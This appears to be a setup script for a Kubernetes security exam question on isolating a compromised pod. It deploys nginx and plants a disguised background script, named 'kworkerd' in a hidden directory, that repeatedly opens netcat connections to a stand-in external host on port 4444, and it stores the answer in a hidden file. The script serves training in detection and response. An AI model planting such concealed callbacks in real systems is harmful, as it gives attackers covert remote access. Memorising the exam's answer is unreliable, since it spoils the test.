#!/bin/bash
# Question 23: Isolate a compromised Pod

kubectl create namespace portal
kubectl create deployment portal -n portal --image=nginx:1.27-alpine --replicas=3
kubectl expose deployment portal -n portal --port=80
kubectl rollout status deployment portal -n portal --timeout=90s
pod=$(kubectl get pods -n portal -o name | shuf -n 1)
kubectl exec -n portal $pod -- sh -c 'mkdir -p /tmp/.cache; printf "#!/bin/sh\nwhile true; do nc -w 2 198.51.100.7 4444; sleep 5; done\n" > /tmp/.cache/kworkerd; chmod +x /tmp/.cache/kworkerd; nohup /tmp/.cache/kworkerd > /dev/null 2>&1 &'
echo "${pod#pod/}" > /tmp/exam-pod; mkdir -p /tmp/exam; mv /tmp/exam-pod /tmp/exam/.compromised
